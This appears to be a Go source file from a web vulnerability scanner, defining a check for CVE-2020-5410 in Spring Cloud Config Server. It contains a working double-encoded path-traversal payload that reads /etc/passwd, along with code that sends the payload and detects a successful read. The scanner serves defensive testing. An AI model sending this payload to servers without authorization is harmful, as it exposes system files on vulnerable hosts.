package apps

import (
	"context"
	"net/http"
	"net/url"
	"regexp"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(SpringCloudConfig{}) }

const ruleSpringCloudConfig = "app.spring-cloud-config.cve-2020-5410"

// configPasswd is /etc/passwd's root line read as a properties file, as
// the Config Server serves it: the key root, the rest its value.
var configPasswd = regexp.MustCompile(`"root"\s*:\s*"[^"]*:0:0:[^"]*"`)

// springConfigProbe is CVE-2020-5410's path: an application name of
// ../../etc/passwd with its slashes encoded twice (decoded once by the
// server, once by the Config Server), and a fragment to drop the suffix
// it adds.
const springConfigProbe = "/..%252F..%252F..%252F..%252F..%252F..%252F..%252F..%252Fetc%252Fpasswd%23yawast/default"

// SpringCloudConfig checks a Spring Cloud Config Server for CVE-2020-5410
// (2.2.x before 2.2.3, 2.1.x before 2.1.9): an application name whose
// slashes are encoded twice climbs out of the configuration directory,
// so anyone reads the server's files as property sources (with the
// native backend, and any backend that falls back to files).
//
// Where /application/default answers as a Config Server (its property
// sources), it asks for the name ../../etc/passwd, encoded twice: /etc/
// passwd's root line in the property sources (the key root) is the
// finding. 2.2.3 refuses the name (400). GET requests only.
type SpringCloudConfig struct{}

func (SpringCloudConfig) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.spring-cloud-config",
		Name: "Spring Cloud Config Server directory traversal (CVE-2020-5410)",
		Description: "On a Spring Cloud Config Server, asks for an application named ../../etc/passwd with its slashes " +
			"encoded twice: /etc/passwd among the property sources means anyone reads the server's files. GET requests only.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "spring", "java", "path-traversal"},
		Rules:         []string{ruleSpringCloudConfig},
	}
}

func (SpringCloudConfig) Run(ctx context.Context, env *engine.Env) error {
	base := strings.TrimSuffix(env.Target.Path, "/")
	ex, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: base + "/application/default"}).String())
	if err != nil || ex.Response.StatusCode != http.StatusOK || !strings.Contains(string(ex.Body), `"propertySources"`) {
		return nil
	}
	req, err := rawRequest(ctx, env, http.MethodGet, base+springConfigProbe, "")
	if err != nil {
		return nil
	}
	probe, err := env.HTTP.Do(req)
	if err != nil || probe.Response.StatusCode != http.StatusOK {
		return nil
	}
	m := configPasswd.Find(probe.Body)
	if m == nil {
		return nil
	}
	ev := probe.Evidence()
	ev.Payload = springConfigProbe
	ev.Highlight = string(m)
	ev.Related = append(ev.Related, ex.Exchange("The Config Server's default configuration"))
	ev.Data = map[string]string{"shown": "an application named ../../etc/passwd (slashes encoded twice) had /etc/passwd " +
		"served as its property source"}
	env.Emit(finding.Finding{RuleID: ruleSpringCloudConfig, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: env.Target.ResolveReference(&url.URL{Path: "/"}).String() + strings.TrimPrefix(base+springConfigProbe, "/"),
			Method: http.MethodGet}, Evidence: ev})
	return nil
}
